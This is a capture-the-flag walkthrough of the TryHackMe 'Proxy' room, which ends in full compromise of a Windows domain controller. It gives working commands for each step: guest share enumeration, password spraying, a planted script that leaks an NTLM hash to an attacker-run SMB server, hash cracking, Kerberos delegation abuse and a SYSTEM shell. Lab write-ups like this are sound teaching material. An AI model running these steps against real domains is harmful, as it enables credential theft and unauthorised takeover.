---
title: "TryHackMe: Proxy"
date: "2026-12-15"
author: frosty
categories:
  - "writeups"
tags:
  - "tryhackme"
---

![Image](assets/img/writeups/tryhackme/proxy/proxy-0-THM-Proxy.png)

## Host Enumeration

Let us begin with an nmap scan of the host to see the running ports. We see that there are quite a few open ports, as is typical with a Windows server. The main ones which we may want to focus on are probably:

- 53/tcp
- 88/tcp
- 135/tcp
- 139/tcp
- 389/tcp
- 445/tcp
- 636/tcp

DNS (53), Kerberos (88) and LDAP/LDAPS (389/636) together are a strong indicator that this host is a Domain Controller. That means our end goal is likely domain compromise rather than just a local foothold.

![Image](assets/img/writeups/tryhackme/proxy/proxy-1-nmap.png)

Let's dive into enumeration of the SMB of the server.

### Enumeration - SMB

Using the below command we can enumerate SMB using nxc. The interesting thing that we see with this command is the "IT-Shared" SMB Share. It is interesting because we have `READ,WRITE` permission even though we are the anonymous/guest user.

```
nxc smb <target-ip> -u 'guest' -p '' --shares
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-2-nxc.png)

While we are here, we can do an RID brute force to enumerate users. RID brute forcing with nxc is an Active Directory enumeration technique that cycles through sequential Relative Identifiers (RIDs) to discover valid domain usernames and groups. Using the `--rid-brute` (or `--rid` short) flag over SMB, `nxc` resolves each RID against the domain's Security Identifier (SID) via RPC calls, allowing us to build a full user list even when standard LDAP queries are restricted.

I'm not sure if the output can be collected in a nice way, you could for sure do some bash-geeking but I'll just select some.

```
nxc smb <target-ip> -u 'guest' -p '' --rid
```

If you do want the bash-geeking version, filtering on `SidTypeUser` gets you a clean list:

```
nxc smb <target-ip> -u 'guest' -p '' --rid-brute | grep SidTypeUser | awk -F'\\' '{print $2}' | cut -d' ' -f1 > users.txt
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-3-nxc-rid.png)

Users:

```
$ cat users.txt
Administrator
guest
krbtgt
DC01$
svc.scanner
svc.mssql
helpdesk.bob
it.admin
```

We'll want to save the host to `/etc/hosts` so we can use the domain name. nxc generates the entry for us, we then append it to `/etc/hosts`.

```
nxc smb <target-ip> -u 'guest' -p '' --generate-hosts-file hosts
cat hosts | sudo tee -a /etc/hosts
```

Now we will connect to the SMB Share manually with `smbclient.py`.

```
smbclient.py guest:''@dc01.ctf.local
# use IT-Shared
# ls *
# mget *
```

Let's download the files `IT-Credentials-Backup.txt`, `IT-Onboarding-Checklist.txt`, and `IT-Portal.html` and read them locally to see if there is any useful information for us.


![Image](assets/img/writeups/tryhackme/proxy/proxy-4-list-files.png)

![Image](assets/img/writeups/tryhackme/proxy/proxy-4.5-IT-Credentials.png)

![Image](assets/img/writeups/tryhackme/proxy/proxy-4.5-Checklist.png)


The file `IT-Credentials-Backup.txt` contains two passwords, which we will try to use with the following commands. I used the grep option to return the successful logins only. We'll use the users list which we created earlier.

```
nxc smb dc01.ctf.local -u users.txt -p '<password-1>' | grep '[+]'
nxc smb dc01.ctf.local -u users.txt -p '<password-2>' | grep '[+]'
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-4.6-Attempt-Creds.png)

This doesn't work, the authentication only works as Guest permission level with the users. Because the Guest account is enabled, Windows maps failed logons to a guest session instead of rejecting them, which nxc marks with `(Guest)`. So a `[+]` here does not mean the password is valid.

So we need to look at another method. It is written in the `IT-Onboarding-Checklist.txt`.

## Steal svc.scanner hash

OK so as written in the IT-Onboarding-Checklist, the service scanner account checks every two minutes for new files to process. We assume that this scanner also executes the files. The good thing is that it checks the `IT-Shared` file share, which we have `READ,WRITE` permission to as enumerated earlier.

Let's make a file which will make a call back to us, where we can steal the hash. When Windows touches a UNC path like `\\attack-box-ip\...`, it automatically tries to authenticate with NTLM as the user running the process. That authentication contains a NetNTLMv2 challenge-response for `svc.scanner`, which is what we capture.

```
$ cat Test-Conn1.ps1
Test-Path \\attack-box-ip\frosty\icon.ico
$ smbclient.py guest:''@dc01.ctf.local
# use IT-Shared
# put Test-Conn1.ps1
# ls
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-5-steal-hash.png)

And then we set up a listener in a second terminal, and wait for the connection. Ideally you set up the listener before putting the file, in case it gets executed exactly when you put it. Depends on the timing of the scheduled task of `svc.scanner`.

This command uses the Impacket toolkit to spin up a temporary SMB file-sharing server that exposes your current working directory `($(pwd))` under the share name `frosty`. The `-smb2support` flag enables SMBv2 support so newer Windows systems will connect, and the server logs the NetNTLMv2 hash of whoever authenticates to it.

```
smbserver.py -smb2support FROSTY $(pwd)
<connection-successful-collect-hash>
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-6-collect-hash.png)

Perfect! Let's put the hash into a file, and let hashcat go over it with a wordlist. Hopefully we can crack the password. Unlike an NT hash, a NetNTLMv2 hash can't be used for pass-the-hash, so we have to crack it (or relay it).

```
$ cat hash
svc.scanner::CTF:AAAA[redacted]00000
$ hashcat -a0 -m5600 hash /usr/share/wordlists/rockyou.txt
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-7-hashcat1.png)

Great, we cracked the password. Now we can authenticate using the svc.scanner account.

## BloodHound with svc.scanner

Let's jump right into BloodHound. BloodHound is an open-source cybersecurity reconnaissance tool that uses graph theory to map and visualize hidden relationships and privilege escalation paths within Active Directory and cloud environments like Microsoft Entra ID.

```
bloodhound-python --zip -c All -d ctf.local -u 'svc.scanner' -p '<secret>' -dc DC01.ctf.local -ns <target-ip>
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-8-bloodhound.png)

We see that the `svc.scanner` user has the `AllowedToDelegate` permission on DC01.ctf.local (domain controller). In BloodHound, the AllowedToDelegate edge represents Kerberos Constrained Delegation (KCD), which permits a specific user or computer account to impersonate any domain user (including Domain Admins) to designated services on a target computer. An attacker who compromises the delegated account can use tools like Rubeus or Impacket to request forged Kerberos service tickets via S4U2self and S4U2proxy extensions on behalf of a privileged user.

Two things can stop this: the account needs protocol transition (`TRUSTED_TO_AUTH_FOR_DELEGATION`) for S4U2self to return a forwardable ticket, and the target user must not be in Protected Users or flagged as "sensitive and cannot be delegated". Neither is the case here.

![Image](assets/img/writeups/tryhackme/proxy/proxy-9-bloodhoundResult.png)

Let's exploit it with the following command:

```
getST.py ctf.local/svc.scanner:'<secret>' -spn cifs/DC01.ctf.local -impersonate Administrator -dc-ip DC01.ctf.local
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-10-getST.png)

If you get `KRB_AP_ERR_SKEW`, your clock is more than 5 minutes off from the DC. Sync it with `sudo ntpdate DC01.ctf.local` and run the command again.

We export the `KRB5CCNAME` environment variable to point Impacket at the newly obtained `.ccache` file, so subsequent tools authenticate using the Administrator's Kerberos ticket instead of a password.

```
export KRB5CCNAME=Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache
```

And now we use smbexec.py to abuse it, and we have a SYSTEM shell on the DC. Use the hostname rather than the IP, as the ticket is only valid for the `cifs/DC01.ctf.local` SPN. You can now read the flag on `C:\Users\Administrator\Desktop\flag.txt`.

```
smbexec.py -k -no-pass ctf.local/Administrator@DC01.ctf.local
```

![Image](assets/img/writeups/tryhackme/proxy/proxy-11-abuse-ST.png)

## Summary

This host included enumeration of SMB, abusing permissions of the anonymous user on the share, abusing the service account including cracking the hash. Following this, we abused the permission AllowedToDelegate and got SYSTEM on the DC.

Thank you for reading.
